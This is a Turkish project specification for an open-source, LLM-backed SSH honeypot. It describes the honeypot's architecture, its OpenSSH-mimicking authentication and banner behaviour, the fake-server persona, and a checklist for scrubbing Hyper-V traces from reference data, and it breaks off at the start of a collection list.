# mirage-of-code — Proje Spesifikasyonu

> Bu belge projenin tam spesifikasyonudur. Ajanın her oturumda okuduğu kısa kurallar `CLAUDE.md` içindedir;
> ayrıntı gerektiğinde ilgili bölüm buradan okunur.
> Kod, yorumlar, commit mesajları ve README **İngilizce**; bu belge, `CLAUDE.md` ve kullanıcıya yapılan
> açıklamalar / milestone özetleri **Türkçe**.
>
> Son güncelleme: 2026-12-08 — ilk inceleme kararları işlendi (Ek A: inceleme maddeleri → bölüm eşlemesi).

---

## 1. Proje nedir?

**mirage-of-code**, açık kaynak, **LLM destekli, orta/yüksek etkileşimli bir SSH honeypot'udur.**

Saldırgan SSH ile "gerçek bir Ubuntu sunucusuna" girdiğini sanır. Aslında karşısında:
- sık kullanılan komutlara **gerçek bir Ubuntu'dan toplanmış statik çıktılarla** ve persona olgularından
  çıktı üreten küçük handler'larla,
- öngörülemeyen komutlara **yerel bir LLM (Ollama) ile üretilmiş tutarlı çıktılarla**

cevap veren sahte bir kabuk vardır. Hiçbir komut gerçekten çalıştırılmaz.

Oturum bittikten sonra sistem şu soruyu cevaplar:

> **"Saldırgan kimdi (bot / insan / LLM ajanı) ve bu oturumdan ne öğrendim?"**

Projenin farkı burada. Mevcut LLM honeypot'ları (Beelzebub, Galah, DECEIVE, shelLM/VelLMes, LLMHoney,
HoneyGPT) büyük ölçüde "gerçekçi cevap üretme" üzerine yoğunlaşıyor. mirage-of-code ise gerçekçiliği bir
araç olarak kullanıp asıl değeri **saldırgan sınıflandırması (gerekçeli)**, ileride de **honeytoken
takibi** ve **ATT&CK eşlemesi** ile üretiyor.

### Ne DEĞİLDİR
- Gerçek bir shell, container veya sandbox değildir; saldırgan komutları **asla** çalıştırılmaz.
- Bir pentest aracı değildir; saldırı yapmaz, dışarıya bağlantı açmaz, SSH tüneli/port yönlendirme vermez.
- Faz 1'de internete açık üretim sistemi değildir; önce localhost'ta geliştirilir.
- Ticari ürün değildir (open source, portföy + öğrenme projesi).

### Temel kavramlar
| Kavram | Açıklama |
|---|---|
| Honeypot | Saldırganı çekmek ve davranışını kaydetmek için kurulan sahte sistem |
| Düşük etkileşim | Sadece giriş denemelerini kaydeder, shell vermez |
| Orta etkileşim | Taklit edilmiş shell (ör. Cowrie) — statik cevaplar |
| Yüksek etkileşim | Gerçek sistem; riskli ve pahalı |
| LLM honeypot | Taklit shell'in bilinmeyen komutlarını LLM ile cevaplar |
| Fingerprinting | Saldırganın sistemin honeypot olduğunu anlaması (sabit host key, algoritma listesi, tutarsız çıktı, gecikme vb.) |
| HASSH | SSH istemci/sunucu algoritma listelerinden çıkarılan parmak izi (JA3'ün SSH karşılığı) |

### Literatürden bilinen sorunlar (tasarımı bunlar belirledi)
- **Veri çölü:** gelen trafiğin çok büyük kısmı basit botlardır; ilginç oturum azdır, çoğu bağlantı shell'e hiç gelmez.
- **Gecikme:** LLM yavaştır, saldırgan bunu fark eder.
- **Tutarlılık:** LLM aynı soruya farklı cevap verirse honeypot ele verir.
- **Fingerprinting:** Vetterl & Clayton taramalarında binlerce honeypot sabit host key, varsayılan banner ve
  SSH algoritma listesi gibi izlerle tespit edilmiştir.

---

## 2. Geliştirme ortamı

| Öğe | Değer |
|---|---|
| Host | Windows 11 Pro, ASUS Zenbook, Core Ultra 9 285H, 32 GB RAM, iGPU |
| Geliştirme | **Windows'ta yerel**, PyCharm. Proje yolu: `D:\Cyber Security Project\Projects-2\mirage-of-code` |
| Kabuk | PowerShell 7 (belgelerdeki komutlar PowerShell uyumludur) |
| Repo | `https://github.com/cyb3rkan/mirage-of-code.git` (HTTPS + Git Credential Manager), branch `main` |
| Satır sonu | `.gitattributes` → tüm metin dosyaları LF (`*.ps1/.bat/.cmd` hariç) |
| Python | 3.12 (uv tarafından yönetilir, `.python-version`), paket yöneticisi **uv** (`uv run`, `uv add`, `uv sync`) |
| Paket | `uv init --package --name mirage`: `src/mirage/`, CLI giriş noktası `mirage` |
| LLM | **Ollama, Windows'a yerel kurulum**, `http://localhost:11434`, native API (`/api/chat`) |
| Referans VM | Hyper-V **ref-ubuntu** (Ubuntu 26.04 LTS, hostname `web-prod-02`), Windows'tan `ssh ubuntu@10.40.40.10` (Internal switch REF-NET, bu arayüzde internet yok) |
| Saldırgan makine | WSL2 **Kali Linux** (mirrored networking). Honeypot'a `127.0.0.1:2222` üzerinden bağlanır; `ssh-audit`, `nmap --script ssh2-enum-algos`, elle etkileşimli testler buradan yapılır |
| CI | GitHub Actions: `ubuntu-latest` + `windows-latest`, `ruff check`, `ruff format --check`, `pytest` |
| Üretim hedefi | Linux (Faz 2: VPS, Docker). Kod platformdan bağımsız kalır |
| Referans repolar | Cowrie ve DECEIVE — **sadece okuma**, çalıştırma (yerel kopya yolu Erkan tarafından belirtilecek) |

> **Performans notu:** Ollama CPU/iGPU'da yavaştır (WSL'de pil modunda ~0.5 tok/s ölçülmüştü). Windows yerel
> kurulumunda gerçek değerler **M0'da `scripts/bench_llm.py` ile prizdeyken** ölçülür. Tasarımın tamamı
> "LLM son çare" ilkesine göre kurulmuştur.

> **WSL'deki eski Ollama servisi** kapatılmalıdır (`sudo systemctl disable --now ollama`); mirrored modda
> Windows Ollama'sıyla aynı 11434 portunu paylaşırlar. (Erkan yapar.)

### 2.1 Platform bağımsızlığı kuralları
- Saldırgan yolları **daima `PurePosixPath`** ile işlenir; `os.path` / `pathlib.Path` sadece projenin kendi
  dosyalarını (config, persona dizini, log) açmak için kullanılır.
- Dosya izinleri (`chmod 0o600` host key için) **sadece POSIX'te** uygulanır; Windows'ta atlanır, uyarı loglanır.
- `loop.add_signal_handler` Windows'ta yoktur; kapanış `KeyboardInterrupt` ile ele alınır.
- Dosyalar açıkça `encoding="utf-8"` ve gerektiğinde `newline="\n"` ile açılır.
- Komut → çıktı eşlemesi dosya adlarına dayanmaz (Windows'ta `|`, `:`, `*`, `?`, `"` geçersiz) — bkz. 5.2.

### 2.2 Ref-ubuntu'dan veri toplama (PowerShell uyumlu)
PowerShell'de `<` yönlendirmesi yoktur. Toplama şöyle yapılır:
```powershell
scp scripts/collect_ref.sh ubuntu@10.40.40.10:/tmp/collect_ref.sh
ssh ubuntu@10.40.40.10 'bash /tmp/collect_ref.sh'          # /tmp/ref-collect.tar.gz üretir
scp ubuntu@10.40.40.10:/tmp/ref-collect.tar.gz data/raw/
uv run python scripts/sanitize_ref.py data/raw/ref-collect.tar.gz data/raw/ref-sanitized
uv run python scripts/sanitize_ref.py --check data/personas/web-prod-02   # iz varsa exit 1
```
`data/raw/` maskelenmemiş gerçek veri içerir: **`.gitignore`'da**, asla commit edilmez. Maskelenmiş çıktı
(`data/raw/ref-sanitized/`) bir **ara alandır**: persona'ya giren dosyalar oradan elle seçilir ve persona
olgularına göre düzenlenir (ör. `ubuntu` → `deploy`). Arşiv güvenli okunur: yalnız `ref-collect/` altındaki
düz dosyalar; `..`, mutlak yol, link, boyut/üye sınırı aşımı atlanır; `tarfile.extract` kullanılmaz.
`machine-id` ve `boot_id` gibi kimlikler maskelenir.

### 2.3 Kali → honeypot erişimi
Honeypot Windows'ta `127.0.0.1:2222`'de dinler; Kali (mirrored mod) aynı loopback'e erişir.
M0'da kod yazmadan doğrulanır:
```powershell
# Windows
uv run python -m http.server 2222 --bind 127.0.0.1
```
```bash
# Kali
curl -sI http://127.0.0.1:2222/      # HTTP/1.0 200 OK beklenir
```
Çalışmazsa: `%UserProfile%\.wslconfig` içinde `[wsl2] networkingMode=mirrored` (gerekirse
`hostAddressLoopback=true`), ardından `wsl --shutdown`. Sonuç ve gereken ayar M0 özetine yazılır.

---

## 3. Mimari

```
                    ┌──────────────────────────────────────────────┐
 Saldırgan ──SSH──▶ │ ssh/ (AsyncSSH)                              │
                    │  server.py   auth, banner, host key, algos   │
                    │  session.py  shell/exec, satır disiplini     │
                    └───────────────┬──────────────────────────────┘
                                    │ komut satırı (str) + oturum ctx
                    ┌───────────────▼──────────────────────────────┐
                    │ engine/                                      │
                    │  router.py   ayrıştır → nereye gidecek?      │
                    │  state.py    cwd, env, history, VFS overlay  │
                    │  static.py   persona çıktıları + handler'lar │
                    │  llm.py      Ollama (son çare), streaming,   │
                    │              guardrails                      │
                    │  prompts.py  system prompt, canary           │
                    └───────────────┬──────────────────────────────┘
                                    │ her olay
                    ┌───────────────▼──────────────┐
                    │ storage/events.py → JSONL     │  (Cowrie uyumlu)
                    └───────────────┬──────────────┘
                                    │ oturum sonrası, offline
                    ┌───────────────▼──────────────┐
                    │ analysis/ features, classifier│ → mirage report
                    │ (mirage + Cowrie log'ları)    │
                    └──────────────────────────────┘
```

### Klasör yapısı
```
mirage-of-code/
├── .github/workflows/ci.yml   # ubuntu-latest + windows-latest: ruff + pytest
├── .gitattributes             # LF normalizasyonu
├── pyproject.toml
├── uv.lock
├── CLAUDE.md                  # ajan kuralları (kısa)
├── docs/
│   ├── SPEC.md                # bu belge
│   └── fingerprint.md         # M1: ssh-audit karşılaştırması + bilinen farklar
├── config.example.yaml        # repoya girer
├── config.yaml                # .gitignore (yerel)
├── src/mirage/
│   ├── __init__.py
│   ├── cli.py                 # typer: serve, report, ...
│   ├── config.py              # pydantic modelleri + YAML yükleme
│   ├── models.py              # ortak veri tipleri (Event, SessionInfo...)
│   ├── render.py              # saldırgan verisini terminale güvenli basma (ANSI escape)
│   ├── ssh/
│   │   ├── server.py
│   │   └── session.py
│   ├── engine/
│   │   ├── router.py
│   │   ├── state.py
│   │   ├── vfs.py             # bellek içi sanal dosya sistemi (PurePosixPath)
│   │   ├── static.py
│   │   ├── handlers/          # uname, free, id, df ... persona olgularından çıktı
│   │   ├── llm.py
│   │   └── prompts.py
│   ├── persona/
│   │   └── loader.py          # persona dizinini okur, doğrular, belleğe yükler
│   ├── storage/
│   │   └── events.py
│   └── analysis/
│       ├── features.py
│       └── classifier.py
├── data/
│   ├── personas/web-prod-02/  # persona.yaml + files/ + outputs/
│   ├── raw/                   # .gitignore — maskelenmemiş ref-ubuntu verisi
│   ├── host_keys/             # .gitignore
│   └── logs/                  # .gitignore
├── scripts/
│   ├── bench_llm.py           # M0: model ölçümü (bağımsız, httpx2)
│   ├── collect_ref.sh         # ref-ubuntu'da çalışır, çıktı toplar
│   ├── sanitize_ref.py        # toplanan çıktıyı maskeler + Hyper-V izi kontrolü
│   ├── pregen.py              # M3: hafif ön üretim
│   └── bot_sim.py             # paramiko ile bot simülasyonu (M4 testi)
├── tests/
│   ├── fakes.py               # FakeLLM vb.
│   └── test_*.py
└── exercises/                 # Erkan'ın alıştırmaları — dokunma
```

### Mimari kurallar (ihlal edilmez)
1. **`engine/` asla `ssh/` import etmez.** Motor, SSH'tan bağımsız saf Python'dur; testleri SSH olmadan çalışır.
2. **LLM bir `Protocol` arkasındadır** (`LLMBackend`); testlerde `FakeLLM` kullanılır. Testler Ollama gerektirmez.
3. **`analysis/` oturum sırasında çalışmaz**; log'lardan offline çalışır ve hem mirage hem Cowrie JSONL okur.
4. **Konfigürasyon sadece `config.yaml`'dan gelir** (pydantic ile doğrulanır). Kodda sabit port/şifre/model adı yok.
5. **Tüm olaylar `storage/events.py` üzerinden yazılır.** Başka yerde `print`/dosya log'u yok (debug logging hariç, `logging` modülüyle).
6. **Persona tek doğruluk kaynağıdır.** Hostname, IP, kullanıcılar, kernel, dosyalar sadece persona'dan okunur;
   statik çıktı, handler'lar ve LLM prompt'u aynı persona'yı kullanır.
7. **Sanal dosya sistemi tamamen bellek içindedir.** Persona dosyaları açılışta belleğe yüklenir; çalışma anında
   saldırgan yolundan gerçek diske hiçbir çözümleme yapılmaz. Saldırgan yolları `PurePosixPath` ile işlenir.
8. **Saldırgan kaynaklı her metin** (girdi, kullanıcı adı, şifre, URL, istemci banner'ı) **operatör ekranına**
   yalnızca `render.py` üzerinden basılır (kontrol karakterleri / ANSI escape'leri görünür hâle getirilir). Bu her
   yolu kapsar: `mirage report`, konsol logging (`render.SafeFormatter` tüm kaydı — AsyncSSH debug mesajları,
   istisna metinleri, traceback'ler — kaçışlar), debug çıktısı. Saldırganın kendi SSH terminaline motorun yazdığı
   çıktı ise ham kalır: bash ne basıyorsa o (ör. `echo -e '\e[31m'`); orası operatör ekranı değildir.
   Faz 2 web paneli: Jinja2 `autoescape=True` zorunlu, saldırgan verisi `|safe`/`Markup` ile işaretlenmez.

---

## 4. Teknoloji yığını

| Paket | Kullanım | Faz |
|---|---|---|
| `asyncssh` | SSH sunucusu | 1 |
| `httpx2` | Ollama native API (`/api/chat`, streaming); ileride Canarytokens | 1 |
| `pydantic` | config ve veri modelleri | 1 |
| `pyyaml` | config / persona | 1 |
| `typer` | CLI | 1 |
| `pytest`, `pytest-asyncio` | test (dev) | 1 |
| `pytest-xdist` | tam test paketini paralel çalıştırma: `pytest -n auto` (dev, M2b sonrası Erkan'ın isteği) | 1 |
| `ruff` | lint + format (dev) | 1 |
| `paramiko` | `scripts/bot_sim.py` (dev) | 1 |
| ~~`bashlex`~~ | **eklenmedi** (M2b kararı): GPLv3+, son sürüm 0.18 (2023-01); proje MIT. Yerine elle yazılmış tokenizer/parser (`engine/lexer.py`, `engine/parser.py`) | — |
| `aiosqlite` | oturum veritabanı | 2 |
| `scikit-learn` | ML sınıflandırıcı | 2 |
| ~~`mitreattack-python`~~ | **eklenmez** (Faz 2 planı, §11 M5): Apache-2.0 ama 22 çalışma anı bağımlılığı (pandas, numpy, pillow…); ATT&CK v20.1 STIX verisinden stdlib `json` ile üretilen küçük bir dosya yeterli | — |
| ~~`pyte`~~ | **eklenmez** (Faz 2 planı, §11 M7): LGPLv3, SGR 8 (gizli metin) desteği yok; yerine testlerde ~100 satırlık kendi ekran modelimiz | — |
| `fastapi`, `uvicorn`, `jinja2` + asciinema-player | web paneli, oturum oynatma | 2 |

- **`openai` paketi kaldırılır** (M0). LLM istemcisi `httpx2` ile Ollama native API'sidir; böylece `num_ctx`,
  `keep_alive` ve `think` istek başına kontrol edilir.
- **`httpx2` (pydantic/httpx2), `encode/httpx` değil.** `encode/httpx` ≤ 0.29.0 sıkıştırılmış yanıtları her
  ağ okumasında sınırsız açar (decompression amplification). Aynı kod `httpx2`'de GHSA-8xx6-hgc6-gc2m /
  CVE-2026-84382 olarak 2.12.0'da düzeltildi; upstream'de düzeltme yok. OpenAI ve Anthropic SDK'ları da `httpx2`
  kullanıyor. API aynı, import adı `httpx2`. Alt sınır `>=2.18.1` (bilinen tüm `httpx2` açıkları kapalı).
- Harici araçlar (Python bağımlılığı değil): `ssh-audit`, `nmap` (Kali'de).

---

## 5. Bileşenlerin ayrıntılı davranışı

### 5.1 SSH katmanı (`ssh/`)

**Dinleme ve anahtar**
- `asyncssh.create_server(...)` ile dinle. **Varsayılan bind: `127.0.0.1:2222`** (config'den).
- **Host key:** ilk çalıştırmada `data/host_keys/` altına üret (ed25519 + rsa + ecdsa — ref-ubuntu'nun sunduğu
  tiplerle aynı), sonra hep aynısını kullan. Her kurulumun kendi anahtarı olur. POSIX'te izin `0600`.

**Banner ve algoritmalar (fingerprint)**
- `server_version` = ref-ubuntu'daki gerçek sshd sürüm dizesi (persona'dan), ör. `OpenSSH_10.x Ubuntu-...`.
  Varsayılan `AsyncSSH_x` dizesi **asla** görünmemeli.
- **Algoritma listeleri** ref-ubuntu'daki sırayla config/persona'dan verilir: `kex_algs`, `encryption_algs`,
  `mac_algs`, `server_host_key_algs`, `compression_algs`. AsyncSSH'ın desteklemediği algoritmalar (ör. OpenSSH'ın
  yeni post-quantum KEX'leri) çıkarılır ve **`docs/fingerprint.md`'de belgelenir.**
- Kabul ölçütü **"neredeyse aynı + farklar belgelenmiş"**: Kali'den `ssh-audit 127.0.0.1 -p 2222` ve
  `nmap -p 2222 --script ssh2-enum-algos,ssh-hostkey 127.0.0.1` çıktısı ref-ubuntu'nunkiyle karşılaştırılır.

**Kimlik doğrulama**
- `SSHServer` alt sınıfı; `password_auth_supported()` → True. **Her deneme** (başarılı/başarısız, kullanıcı adı,
  şifre) loglanır. Public key denemeleri reddedilir ama anahtar parmak izi loglanır.
- **Kimlik bilgisi politikası** (config'den, `auth.policy`):
  - `list`: sadece config'deki kullanıcı/şifre çiftleri,
  - `list_or_common`: config çiftleri + yaygın zayıf çiftler listesi,
  - `nth_attempt`: aynı kaynak IP'den N. denemede (varsayılan 3) kabul — Cowrie benzeri.
  Kabul edilen şifre oturum boyunca "doğru şifre" olarak hatırlanır (`sudo` tutarlılığı).
- **OpenSSH davranışı taklidi:** başarısız şifrede gecikme (config; ref-ubuntu'da ölçülen 3.1 sn ± 0.05),
  `MaxAuthTries` (varsayılan 6; public key denemeleri de sayılır) dolunca ~1.55 sn sonra OpenSSH ile aynı kopma
  (`Disconnect code 2: Too many authentication failures`). Auth yöntemleri `publickey,password`
  (keyboard-interactive kapalı). Ölçümler ve farklar: `docs/fingerprint.md`.
- Persona'nın `sshd_config`'i bu davranışla **tutarlı** olmalı: kötü yapılandırılmış sunucu →
  `PermitRootLogin yes`, `PasswordAuthentication yes`.
- **MaxStartups** (persona `sshd_config`, varsayılan `10:30:100`): kimlik doğrulamamış bağlantı sayısı `start`'ı
  aşınca yeni bağlantı `rate`%'den `full`'da %100'e doğrusal artan olasılıkla düşürülür (OpenSSH
  `should_drop_connection()` formülü). Düşürülen bağlantıya banner yerine `Not allowed at this time\r\n` yazılıp
  FIN ile kapatılır (ref-ubuntu'da ölçüldü). Ceza yok. Düşürmeler tek tek değil, 10 sn'lik özet olay olarak
  loglanır (`mirage.connection.dropped`). `PerSourcePenalties` taklidi **Faz 2**'de config seçeneği olarak gelir,
  **varsayılanı kapalı** (botları da keser, veri azalır).
- **Kaynak adres başına açık bağlantı sınırı (M8a):** `limits.max_connections_per_source` (varsayılan 10). Aşan
  bağlantı MaxStartups ile aynı yanıtı alır ve aynı özet olayda `max_connections_per_source` olarak sayılır.

**İstemci bilgisi**
- `client_version` (banner) loglanır. İstemci KEX listesi ve HASSH Faz 2.

**Kanal ve istekler**
- Kanal tipleri — hepsi aynı motora gider:
  - **shell (PTY'li veya PTY'siz):** satır satır okunur, her satır motora verilir, prompt yazılır.
  - **exec:** `process.command` dolu gelir. Komut motora verilir, çıktı yazılır, uygun exit status ile kanal kapanır.
  - Log'a: `channel_id`, `channel_type` (`shell`/`exec`), `pty_requested`, `term_type`, `term_size`.
- **Reddedilip loglanan istekler:** `direct-tcpip` / `forwarded-tcpip` (port yönlendirme — botlar SSH'ı proxy
  olarak kullanır), `tcpip-forward`, `env` değişkenleri (loglanır, kabul edilmez), agent forwarding, X11.
  Hiçbir dış bağlantı açılmaz. Red yanıtı persona'nın `ssh.sshd_config`'iyle tutarlıdır: `AllowTcpForwarding no`
  → OpenSSH'ın yanıtı (`administratively prohibited`, açıklama `open failed`); persona izin veriyorsa bile
  bağlantı açılmaz, "Connection refused" (çıkışı filtrelenmiş sunucu). `PermitRootLogin` ve
  `PasswordAuthentication` da auth davranışını belirler. `env`: protokol düzeyinde kabul edilir ama sadece loglanır, hiçbir yere uygulanmaz. Agent ve X11
  istekleri reddedilir ama **loglanamaz** (AsyncSSH bu istekler için kanca sunmuyor).
- **SCP / SFTP:** Faz 1'de desteklenmez. SFTP subsystem isteği ve `scp -t/-f` exec'leri **loglanır** ve gerçekçi
  bir hatayla reddedilir. Olayın gerçekten log'a düştüğü testle doğrulanır.

**Oturum tanımı**
- **Oturum = TCP bağlantısı** (Cowrie ile aynı). Bir bağlantıdaki birden çok kanal `channel_id` ile ayrılır.
  Oturum id'si kısa rastgele hex'tir.

**Satır disiplini (önemli)** — tuş vuruşu analizi için ham girdi lazım. AsyncSSH'ın line editor'ü
**kapalı** (`line_editor=False`); minimal kendi disiplinimiz:
- gelen her karakteri echo et (PTY varsa),
- Backspace (`\x7f`, `\x08`) son karakteri siler, ekrandan `\b \b` ile temizler,
- Enter (`\r` / `\n`) satırı tamamlar,
- Ctrl+C (`\x03`) satırı iptal eder (`^C` + yeni prompt), Ctrl+D (`\x04`) boş satırda oturumu kapatır,
- **Bracketed paste:** PTY'li oturumda her prompt'tan önce `ESC[?2004h`, satır tamamlanınca `ESC[?2004l`
  gönderilir (Ubuntu bash 5.x davranışı — ref-ubuntu'dan doğrula). `ESC[200~ … ESC[201~` arasındaki metin
  yapıştırılmış kabul edilir, işaretçiler satırdan ayıklanır ve `paste` olarak loglanır.
- **Tab (`\t`):** Faz 1'de tamamlama yok (zil `\x07` veya hiçbir şey — ref-ubuntu davranışına göre), ama sayılır ve loglanır.
- ANSI ok tuşu dizileri (`ESC[A` vb.) Faz 1'de yutulur (history gezinme Faz 2); yine de sayılır.
- Kapanmamış tırnak / sondaki `\` → bash gibi PS2 (`> `) ile devam satırı istenir; parse hatası basılmaz.
- **Pencere boyutu değişimi** (`terminal_size_changed`) loglanır.
- Her gelen **veri parçası** zaman damgasıyla loglanır (`mirage.input.raw`: `len`, `backspaces`, `tabs`,
  `arrows`, `paste`, `ts_delta_ms`; içerik yok, şifre alanları asla).

**Prompt ve giriş**
- Prompt: `user@hostname:cwd$ ` (root için `#`), cwd `~` kısaltmalı — tamamen state'ten.
- Girişte MOTD (persona'dan, dinamik alanlarla) ve `Last login: <tarih> from <ip>` satırı (persona'daki kurgusal
  son girişten veya bu kaynağın önceki oturumundan — dinamik).

**Limitler (config'den)**
- Boşta kalma zaman aşımı (varsayılan 180 sn), toplam oturum süresi (varsayılan 30 dk).
- Eşzamanlı bağlantı sınırı (varsayılan 50); fazlası bağlantıda reddedilir.
- Oturum başına **kademeli** log bayt sınırı (ayrıntı: §6).

### 5.2 Persona (`data/personas/<ad>/`, `persona/loader.py`)

Persona, sahte sunucunun kimliğidir. Faz 1'de tek persona: **`web-prod-02`**.

**Hikâye:** küçük bir şirketin, bir bulut sağlayıcısında (KVM tabanlı VPS) çalışan Ubuntu 26.04 LTS web
sunucusu: nginx ve MySQL (php-fpm yok: 26.04'te `php` paketi ref'te kurulu değil, tutarsızlık riski).
**Kötü yapılandırılmış:** şifreyle root girişine izin veriyor.
- Sanallaştırma: **KVM** (`systemd-detect-virt` → `kvm`, `lscpu` "Hypervisor vendor: KVM").
- NIC: **virtio** (`virtio_net`, arayüz adı ref-ubuntu'daki adlandırma şemasına uygun, ör. `ens3`), MAC öneki
  **`52:54:00`**.
- CPU: sunucu sınıfı **Xeon / EPYC** model adı (ör. "Intel Xeon Processor (Icelake)" veya "AMD EPYC-Milan
  Processor" — KVM'nin model adlandırmasıyla), çekirdek sayısı ve RAM bir VPS'e uygun (ör. 4 vCPU / 8 GB).
- Ağ: VPS sağlayıcısının **NAT'lı özel ağı** (`10.114.0.7/20`, ağ geçidi `10.114.0.1`). Public IP
  kullanılmaz: saldırganın bağlandığı adresle çelişebilecek bir public IP hiçbir çıktıda görünmez.
- Bu değerler `lscpu`, `/proc/cpuinfo`, `nproc`, `free`, `/proc/meminfo`, `dmidecode`, `ip a` dahil **her
  yerde aynı** olmalıdır.
- **Olgular tek yerde (M2b):** `persona.yaml`'daki `os`, `kernel`, `hardware`, `network`, `boot_time`,
  `processes` bölümleri. `persona/facts.py` bunlardan dosyaları üretir (`/etc/passwd`, `group`, `shadow`,
  `gshadow`, `hosts`, `os-release`, `lsb-release`, `issue`, `/proc/version`, `cpuinfo`, `meminfo`,
  `/proc/uptime` ve `loadavg` (dinamik), `sshd_config` (dağıtım şablonu + `ssh.sshd_config`)); handler'lar
  ve MOTD aynı olgulardan hesaplanır. `files/` altındaki dosya üretilenin yerine geçer; `sshd_config`
  şablonu ise her zaman persona ayarlarıyla işlenir.

```
data/personas/web-prod-02/
├── persona.yaml      # hostname, os, kernel, ip/mac, kullanıcılar, PATH programları, ssh banner + algoritmalar,
│                     # motd, uptime tabanı, cpu/ram, auth politikası ipuçları, hata mesajı şablonları
├── programs.tsv      # ref'teki tüm /usr/bin, /usr/sbin, /etc/alternatives girdileri: tür, mod, sahip,
│                     # boyut, mtime, link hedefi, Debian paketi (scripts/import_programs.py, M3a)
├── sockets.tsv       # ref'te root ile `ss -an`/`-anp`: persona süreçlerine eşlenmiş soketler ve
│                     # sahipleri pid:fd (scripts/import_sockets.py, M3a)
├── files/            # sanal dosya sistemi: gerçek yol yapısında içerikler
│   ├── etc/passwd
│   ├── etc/os-release
│   └── ...
└── outputs/
    ├── index.yaml    # komut (normalize) → çıktı dosyası + exit status + şablon alanları
    └── *.txt         # güvenli adlı çıktı dosyaları (ör. ps_aux.txt)
```

- **Komut eşleme:** dosya adına değil `outputs/index.yaml`'a dayanır. Anahtar normalize edilmiş komuttur
  (fazla boşluklar atılır). Tam eşleşme yoksa handler'a, o da yoksa LLM'e gidilir. Bir girdi `file`
  (güvenli ad: `[a-z0-9][a-z0-9_.-]*.txt`, symlink yok, boyut sınırlı), `status`, `stderr` ve `template`
  (`str.format` alanları: `{hostname}`, `{uid}`, `{user_unit}`...) taşır. `persona.yaml`'da `outputs`
  anahtarı reddedilir: hazır çıktılar yalnız `outputs/` dizininden gelir.
- **Handler'lar (`engine/handlers/`):** `system.py` (`uname`, `id`, `groups`, `whoami`, `hostname`, `nproc`,
  `date`, `free`, `df`, `lscpu`, `lsb_release`, `systemd-detect-virt`, `hostnamectl`), `procs.py` (`ps`,
  `uptime`, `w`, `who`), `net.py` (`ip`), `motd.py` (giriş banner'ı + `Last login`), `timefmt.py` (platformdan
  bağımsız GNU `strftime`). Persona olgularından çıktı üretir; bayrak kombinasyonlarını (`uname -a` ≡
  `uname -snrvmpio`, `uname -an`...) doğru işler. Modellenmemiş bir seçenek `Unhandled` fırlatır →
  `pending` rotası (M3'te LLM); yarım çıktı basılmaz. `ifconfig`, `netstat`, `last` ref'te kurulu değil →
  `command not found`. Hazır çıktı ile handler aynı persona olgusundan beslenir. M3a: `sockets.py` (`ss`,
  `sockets.tsv` + oturum durumu), `findutils.py` (`find`), `sortutils.py` (`sort`, `uniq`, `cut`, `tr`).
- **Programların LLM sınıfı (M3a, `engine/llmpolicy.py`):** her program `programs.tsv`'deki Debian paketine
  göre sınıflanır. `NEVER`: çıktısı VFS'e/stdin'e bağlı (coreutils, findutils, grep, sed, arşivler), etkileşimli
  (editör, pager), yorumlayıcı, ağ istemcisi veya kimlik bilgisi işleyen programlar; `STATE`: durumdan türetilen
  (procps, iproute2, systemd, util-linux'un sistem araçları...); `FREE`: geri kalanı. Handler'ı olmayan veya
  `Unhandled` fırlatan bir `NEVER` programı **`unmodelled`** rotasına düşer: boş çıktı, LLM'e asla gitmez.
  `STATE`/`FREE` `pending` kalır (M3b'de LLM kararı, `STATE` yalnız durum anlık görüntüsüyle).
- **Dinamik alanlar:** `uptime`, `date`, `w`, `ps`, `last` gibi zamana bağlı çıktılar şablonlanır
  (uptime = taban + geçen süre); statik dosyada sabit saat kalmaz.
- **Hata mesajı şablonları:** Ubuntu 26.04'te coreutils ve sudo'nun Rust sürümleri (`uutils`, `sudo-rs`)
  varsayılan olabilir; hata ve `--version` metinleri GNU'dan farklı olabilir. **ref-ubuntu'dan doğrula** ve
  hata metinlerini de topla: `ls /yok`, `cat /yok`, `cd /yok`, `cat /etc/shadow` (yetkisiz kullanıcıyla),
  `mkdir` var olan dizin, `rm` olmayan dosya, `sudo` yanlış şifre, `x: command not found`, `ls --version`,
  `sudo --version`. LLM'in GNU alışkanlıklarıyla çelişmemesi için bu şablonlar prompt'a da girer.
- **Ön üretim (pre-generation) ilkesi:** LLM mümkün olduğunca çalışma anında değil **hazırlık anında**
  kullanılır. Hafif sürümü M3'tedir (5.3.4); tam `mirage persona build` Faz 2.

**Maskeleme ve Hyper-V izi kontrol listesi (`sanitize_ref.py`)** — ref-ubuntu bir Hyper-V VM'idir.
Script hem maskeler hem de çıktı dizininde aşağıdaki izleri **arar ve bulursa başarısız olur** (CI'da persona
dizini üzerinde de test olarak çalışır):

| İz | Nerede görünür | Persona karşılığı |
|---|---|---|
| MAC öneki `00:15:5d` | `ip a`, `ifconfig`, `/sys/class/net/*/address` | `52:54:00:xx:xx:xx` |
| `Hypervisor vendor: Microsoft` | `lscpu` | `KVM` |
| `hypervisor` flag + Intel Core Ultra model adı | `/proc/cpuinfo`, `lscpu` | Xeon/EPYC model adı (flag kalır — KVM'de de var) |
| `microsoft` | `systemd-detect-virt`, `hostnamectl` | `kvm` |
| `Virtual Machine`, `Microsoft Corporation`, `Hyper-V UEFI` | `dmidecode`, `/sys/class/dmi/id/*` | KVM/QEMU değerleri (ör. `QEMU`, `Standard PC (Q35 + ICH9, 2009)`) |
| `hv_vmbus`, `hv_netvsc`, `hv_storvsc`, `hv_utils`, `hyperv_*` | `lsmod`, `dmesg`, `/proc/modules` | `virtio_net`, `virtio_blk`/`virtio_scsi`, `virtio_pci` |
| `eth0` + `hv_netvsc` sürücüsü | `ethtool -i`, `ip a` | virtio arayüz adı |
| `sda` + Hyper-V disk modeli | `lsblk`, `/proc/partitions`, `df` | `vda` (virtio_blk) |
| `microsoft-standard`, `WSL` | kernel dizeleri, `/proc/version` | — (olmamalı) |
| `10.40.40.x`, `REF-NET`, `172.29.x.x` | `ip a`, `ip r`, `/etc/hosts`, `/etc/netplan/*`, MOTD | NAT'lı `10.114.0.0/20` özel ağ |
| `efivarfs`, `Chassis Asset Tag` | `df`, `mount`, `hostnamectl`, `dmidecode` | SeaBIOS (UEFI yok), satır silinir |
| `ubuntu` (gerçek kullanıcı), `cyb`, `sahin`, `kali` | `/etc/passwd`, `home`, `w`, `last` | persona kullanıcıları |
| Core Ultra / laptop izleri, 32 GB RAM | `lscpu`, `free`, `/proc/meminfo` | VPS değerleri |

Liste, ref-ubuntu'da `grep -ri` ile yeni izler bulundukça genişletilir.

**Ref-ubuntu'dan toplama (`collect_ref.sh`)** — komut çalıştırma bölüm 2.2'deki gibi. Başlangıç listesi:
